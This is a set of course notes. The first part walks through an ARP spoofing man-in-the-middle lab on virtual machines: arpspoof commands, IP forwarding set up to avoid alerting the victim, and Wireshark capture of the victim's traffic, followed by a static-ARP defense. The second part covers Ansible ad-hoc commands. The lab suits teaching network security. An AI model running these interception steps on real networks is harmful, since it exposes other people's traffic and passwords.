# Week 13 — ARP Spoofing Attack Lab & Ansible Ad-Hoc Commands
**Date: May 26**

---

## 1. ARP Spoofing — Man-in-the-Middle Attack

### Background: What is ARP?

**ARP** = Address Resolution Protocol

When machine A wants to send data to machine B, it knows B's IP address but needs B's MAC address (hardware address). ARP broadcasts: "Who has IP 10.0.2.4? Tell me your MAC address."

```
A (10.0.2.3) → broadcasts: "Who has 10.0.2.4?"
B (10.0.2.4) → replies:    "I'm 10.0.2.4, my MAC is 08:00:27:5a:ca:15"
A → stores this in its ARP cache
```

**ARP has no authentication.** Any machine can reply to an ARP request, even if it's lying. This is the root of ARP spoofing.

---

### Lab Setup

The class used **VMware Workstation** / **VirtualBox** with NAT networking.

> VMware Workstation's NAT networking is equivalent to VirtualBox's NATNETWORK.

| Machine | Role | IP |
|---|---|---|
| A | Hacker | 10.0.2.3 |
| B | Victim | 10.0.2.4 |
| Router/Gateway | Gateway | 10.0.2.1 |

### Verify Connectivity First

**On B (victim):**
```bash
ping 8.8.8.8     # Confirm B has internet access
```

### Before the Attack — B's ARP Table

**On B:**
```bash
arp -a
# or
arp -n
```

**Output (before attack):**
```
Address      HWtype  HWaddress           Flags Mask  Iface
10.0.2.1    ether   52:54:00:12:35:00   C           enp0s3  ← router
10.0.2.2    ether   08:00:27:5a:ca:15   C           enp0s3
```

B correctly associates the router (10.0.2.1) with its real MAC address (`52:54:00:12:35:00`).

---

### Step 1: Install Attack Tools on A

```bash
# On machine A (hacker):
sudo apt install dsniff wireshark wireshark-*
```

- `dsniff` includes `arpspoof`
- `wireshark` captures packets

---

### Step 2: Enable IP Forwarding on A

So that B's traffic passes through A instead of being dropped:

```bash
# On A:
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

Without IP forwarding, B would lose internet access during the attack, which might alert the victim.

---

### Step 3: Launch the ARP Spoofing Attack

The attack works by sending fake ARP replies to poison B's ARP cache.

```bash
# Tell B that A's MAC is the router (10.0.2.1)
sudo arpspoof -t 10.0.2.4 10.0.2.1

# Simultaneously (in another terminal), tell the router that A's MAC is B
sudo arpspoof -t 10.0.2.1 10.0.2.4
```

**`arpspoof -t [target] [host_to_impersonate]`**
- `-t 10.0.2.4` = send fake ARP replies to B
- `10.0.2.1` = pretend to be the router

---

### After the Attack — B's Poisoned ARP Table

**On B:**
```bash
arp -n
```

**Output (after attack):**
```
Address      HWtype  HWaddress           Flags Mask  Iface
10.0.2.1    ether   08:00:27:40:f1:a0   C           enp0s3  ← router MAC changed!
10.0.2.2    ether   08:00:27:5a:ca:15   C           enp0s3
10.0.2.3    ether   08:00:27:40:f1:a0   C           enp0s3  ← same MAC as "router"!
```

In Chinese from the class notes: **詐騙後,B的arp情況,router的mac address跟A的mac address一樣了**
(After the scam, B's ARP shows that the router's MAC address is the same as A's MAC address)

Now when B sends packets to the "router" (10.0.2.1), the traffic actually goes to A (the hacker). A then forwards it to the real router. B has no idea.

---

### Step 4: Capture Traffic with Wireshark

While arpspoof runs, open Wireshark on A:
```bash
sudo wireshark &
```

Select the network interface and start capturing. You'll see ALL of B's traffic — including unencrypted HTTP requests and potentially passwords.

---

### Defense: Static ARP Entries

To protect against ARP spoofing, you can manually set a static (unchangeable) ARP entry:

```bash
sudo arp -s 192.168.1.100 00:11:22:33:44:55
```

This tells the OS: "192.168.1.100 always maps to this MAC, ignore any ARP replies saying otherwise."

**Limitation:** You have to know the correct MAC addresses in advance and do this for every critical host.

---

## 2. Ansible — Ad-Hoc Commands

With the 3-VM setup from Week 12 (controller, web, db), the lecture ran live Ansible commands.

### Ansible Operation Modes

| Mode | Description |
|---|---|
| **Ad-hoc** | Single one-off commands — quick tests and tasks |
| **Playbook** | YAML scripts — the real-world usage for complex automation |

---

### Ad-Hoc Command Syntax

```bash
ansible [target] -m [module] -a "[arguments]"
```

| Part | Meaning |
|---|---|
| `[target]` | Which hosts (from inventory): `all`, `server1`, or specific hostname |
| `-m [module]` | Which module to use (default: `command`) |
| `-a "[args]"` | Arguments to pass to the module |

---

### Module: `command` (Default)

Run a simple shell command:

```bash
ansible server1 -m command -a "ifconfig"
# Runs ifconfig on the web server and returns output to controller
```

The `-m command` is optional since `command` is the default:
```bash
ansible server1 -a "ifconfig"   # same thing
```

**Limitation of `command` module:** Cannot handle shell features like pipes (`|`), redirects (`>`), or variables. If you try:
```bash
ansible server1 -a "ifconfig | grep inet"
# ERROR: |, >, < are not supported
```

---

### Module: `shell`

For commands that need shell features (pipes, variables):

```bash
ansible server1 -m shell -a "ifconfig | grep inet"
# Works! Shell module spawns a full bash shell
```

---

### Module: `command` with `chdir`

Change directory before executing:

```bash
# Default execution path is /root
ansible server1 -m command -a "pwd"
# Output: /root

# Change to /tmp first, then execute
ansible server1 -m command -a "chdir=/tmp pwd"
# Output: /tmp

# Switch to /tmp then run ls -l
ansible server1 -m command -a "chdir=/tmp ls -l"
# Output: total 60, list of /tmp contents
```

**Demo from class:**
```
root@controller:/home/user# ansible server1 -m command -a "chdir=/tmp ls -l"
[WARNING]: Host 'web' is using the discovered Python interpreter at '/usr/bin/python3.10'
web | CHANGED | rc=0 >>
total 60
drwx------ 2 root root 4096 26 10:10 ansible_ansible.legacy...
-rw-rw-r-- 1 user user   50 26 10:36 ansible_ansible.legacy.command_payload...
-rw-r--r-- 1 root root   0  26 10:11 snap-private-tmp
```

---

### Count Available Modules

```bash
ansible-doc -l | wc -l
# Shows total number of available modules (typically 3000+)
```

---

### Module: `shell` with redirect

```bash
ansible server1 -m shell -a "chdir=/tmp echo haaa > a.txt"
# Creates a.txt in /tmp on the web server with content "haaa"
```

---

### Module: `apt` — Install/Remove Software

```bash
# Install apache2
ansible server1 -m apt -a "name=apache2 state=present"

# Remove apache2
ansible server1 -m apt -a "name=apache2 state=absent"

# Install multiple packages at once
ansible server1 -m apt -a "name=apache2,git,wget,vim state=present"
```

`state=present` = ensure it's installed
`state=absent` = ensure it's removed

**Check if it's installed:**
```bash
dpkg -l | grep apache2
```

---

### Module: `copy` — Transfer Files from Controller to Server

```bash
ansible server1 -m copy -a "src=/root/1.txt dest=/tmp/1.txt backup=yes mode=664 owner=user group=user"
```

Parameters:
| Param | Meaning |
|---|---|
| `src=` | Source file on the controller |
| `dest=` | Destination path on the managed server |
| `backup=yes` | Keep a backup of the existing file if overwritten |
| `mode=664` | Set file permissions |
| `owner=user` | Set file owner |
| `group=user` | Set file group |

---

### Module: `fetch` — Copy Files FROM Server to Controller

```bash
ansible server1 -m fetch -a "src=/tmp/2.txt dest=/root"
```

Note: 從遠端拷貝到本地 = "copy from remote to local"

`fetch` is the reverse of `copy` — it pulls files down to the controller.

---

## 3. Summary Table

### ARP Spoofing

| Command | Purpose |
|---|---|
| `arp -n` | View ARP cache (no DNS resolve) |
| `sudo apt install dsniff wireshark` | Install attack tools |
| `echo 1 > /proc/sys/net/ipv4/ip_forward` | Enable IP forwarding (MITM) |
| `sudo arpspoof -t [victim] [router]` | Poison victim's ARP cache |
| `sudo arp -s IP MAC` | Add static ARP entry (defense) |

### Ansible Ad-Hoc

| Command | Purpose |
|---|---|
| `ansible server1 -a "command"` | Run command (default module) |
| `ansible server1 -m shell -a "cmd"` | Run command with shell features |
| `ansible server1 -m apt -a "name=X state=present"` | Install package |
| `ansible server1 -m apt -a "name=X state=absent"` | Remove package |
| `ansible server1 -m copy -a "src=X dest=Y"` | Copy file to server |
| `ansible server1 -m fetch -a "src=X dest=Y"` | Fetch file from server |
| `ansible-doc -l \| wc -l` | Count available modules |
